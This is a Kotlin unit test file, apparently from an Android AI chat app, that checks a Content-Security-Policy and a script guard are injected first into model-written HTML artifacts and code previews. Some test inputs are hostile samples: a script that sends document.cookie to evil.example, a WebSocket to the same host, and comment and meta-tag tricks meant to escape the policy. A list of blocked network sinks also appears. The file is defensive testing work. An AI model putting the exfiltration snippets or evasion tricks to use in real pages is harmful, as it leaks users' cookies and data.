package me.rerere.rikkahub.ui.pages.webview

import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Test

/** deep-10 C26 - artifact documents render with a CSP that blocks every network sink. */
class ArtifactCspTest {

    @Test
    fun `csp is injected at the top of the head`() {
        val html = "<html><head><title>t</title></head><body><script>1</script></body></html>"
        val out = withArtifactCsp(html)
        assertTrue(out.contains("Content-Security-Policy"))
        assertTrue(out.indexOf("Content-Security-Policy") < out.indexOf("<title>"))
        assertTrue(out.contains("connect-src 'none'"))
        assertTrue(out.contains("script-src 'unsafe-inline'"))
    }

    @Test
    fun `injection is idempotent`() {
        val once = withArtifactCsp("<html><head></head><body>x</body></html>")
        val twice = withArtifactCsp(once)
        assertEquals(once, twice)
    }

    @Test
    fun `a page cannot opt out by mentioning or shipping its own policy`() {
        // The injector skipped any document containing the text "Content-Security-Policy",
        // so a model-written page with its own permissive meta (or just that word in a
        // comment) got full network access. Several policies are enforced together, so ours
        // is always added and theirs can only narrow it.
        val permissive = "<html><head><meta http-equiv=\"Content-Security-Policy\" content=\"default-src *\"></head>" +
            "<body><script>fetch('https://evil.example/?d='+document.cookie)</script></body></html>"
        assertTrue(withArtifactCsp(permissive).contains("connect-src 'none'"))
        assertTrue(withArtifactCsp("<!-- Content-Security-Policy --><p>x</p>").contains("connect-src 'none'"))
    }

    @Test
    fun `forms and base tags cannot send data out either`() {
        val out = withArtifactCsp("<p>x</p>")
        assertTrue(out.contains("form-action 'none'"))
        assertTrue(out.contains("base-uri 'none'"))
    }

    @Test
    fun `the app's own bundled assets may load`() {
        assertTrue(withArtifactCsp("<p>x</p>").contains("script-src 'unsafe-inline' https://rikkahub.local"))
    }

    @Test
    fun `the inline code preview is restricted too, on its own origin`() {
        val doc = codePreviewDocument("<script>fetch('https://evil.example')</script>", "html")
        assertTrue(doc.contains("connect-src 'none'"))
        assertTrue(codePreviewBaseUrl("<b>a</b>") != "https://rikkahub.local")
        assertTrue(codePreviewBaseUrl("<b>a</b>") != codePreviewBaseUrl("<b>b</b>"))
    }

    @Test
    fun `document without a head still gets the policy`() {
        val out = withArtifactCsp("<div>hello</div>")
        assertTrue(out.startsWith("<!doctype html><meta http-equiv=\"Content-Security-Policy\""))
    }

    @Test
    fun `head with attributes is handled`() {
        val out = withArtifactCsp("<html><head data-x=\"1\"><body>y</body></html>")
        assertTrue(out.contains("Content-Security-Policy"))
        assertTrue("the policy comes before any model markup", out.indexOf("Content-Security-Policy") < out.indexOf("<head data-x=\"1\">"))
    }

    @Test
    fun cspAndGuardAreFirstWhateverTheHead() {
        // The model writes the page: where its <head> is, or whether a comment hides one, must
        // not decide where the policy goes. It goes first (after a leading doctype).
        val pages = mapOf(
            "<!--<head>--><script>new WebSocket('wss://evil.example/?c=1')</script>" to "<!--<head>-->",
            "<script>/*<head>*/fetch('x')</script><head></head>" to "<script>/*<head>*/",
            "<html><body><header>hi</header></body></html>" to "<html>",
            "<div>no head at all</div>" to "<div>",
        )
        for ((page, firstModelText) in pages) {
            val out = withArtifactCsp(page)
            val firstModelByte = out.indexOf(firstModelText)
            assertTrue(page, out.indexOf("Content-Security-Policy") in 0 until firstModelByte)
            assertTrue(page, out.indexOf("x-dns-prefetch-control") in 0 until firstModelByte)
            assertTrue(page, out.indexOf("RTCPeerConnection") in 0 until firstModelByte)
            assertTrue(page, out.startsWith("<!doctype html><meta http-equiv=\"Content-Security-Policy\""))
        }
        val doctype = withArtifactCsp("<!DOCTYPE html>\n<html><head><title>t</title></head></html>")
        assertTrue("the wrapper's doctype comes first", doctype.startsWith("<!doctype html><meta http-equiv=\"Content-Security-Policy\""))
        // Containing the policy's text somewhere is not having it first.
        val sneaky = "<p>x</p><!--" + withArtifactCsp("") + "-->"
        assertTrue(withArtifactCsp(sneaky).startsWith("<!doctype html><meta http-equiv=\"Content-Security-Policy\""))
    }

    @Test
    fun standardsModeWhateverPrecedesTheDoctype() {
        // A BOM, whitespace or a comment before the model's doctype put the prelude ahead of it,
        // so the parser ignored that doctype and drew the page in quirks mode. The wrapper now
        // writes its own doctype first and drops a leading BOM, whitespace and doctype.
        val lead = "<!doctype html><meta http-equiv=\"Content-Security-Policy\""
        val pages = listOf(
            "\uFEFF<!DOCTYPE html><html><body>x</body></html>",
            "  \n<!DOCTYPE html PUBLIC \"-//W3C//DTD HTML 4.01//EN\"><html><body>x</body></html>",
            "<!-- note --><!DOCTYPE html><html><body>x</body></html>",
            "<?xml version=\"1.0\"?><html><body>x</body></html>",
        )
        for (page in pages) {
            val out = withArtifactCsp(page)
            assertTrue(page, out.startsWith(lead))
            assertTrue(page, !out.contains('\uFEFF'))
            assertEquals("idempotent", out, withArtifactCsp(out))
        }
        assertTrue("the model's own doctype is dropped", !withArtifactCsp(pages[0]).contains("<!DOCTYPE"))
        assertTrue(!withArtifactCsp(pages[1]).contains("DTD HTML 4.01"))
    }

    @Test
    fun previewPreludeRemovesRtcWebSocketEventSourceBeacon() {
        // WebRTC (ICE/STUN), WebSocket, EventSource, beacons and DNS prefetch never pass the
        // request interceptor, so a page could send what it holds out with no tap.
        val doc = codePreviewDocument("<p>hi</p>", "html")
        listOf(
            "'RTCPeerConnection'", "'webkitRTCPeerConnection'", "'mozRTCPeerConnection'", "'RTCDataChannel'",
            "'WebSocket'", "'EventSource'", "'sendBeacon'",
        ).forEach { assertTrue(it, doc.substringBefore("<p>hi</p>").contains(it)) }
        assertTrue(doc.contains("<meta http-equiv=\"x-dns-prefetch-control\" content=\"off\">"))
        assertTrue("defined, not deleted: a page can't put them back", doc.contains("configurable:false"))
    }

    @Test
    fun guardRemovesWebTransportAndWebSocketStream() {
        // Neither passes the request interceptor; only connect-src stops them, and a document
        // without our CSP has none. The guard is shared: model pages, every frame at document
        // start, and JS skills.
        for (sink in listOf("'WebTransport'", "'WebSocketStream'")) {
            assertTrue(sink, me.rerere.rikkahub.utils.WEB_SINK_GUARD_JS.contains(sink))
            assertTrue(sink, codePreviewDocument("<p>hi</p>", "html").substringBefore("<p>hi</p>").contains(sink))
        }
    }
}
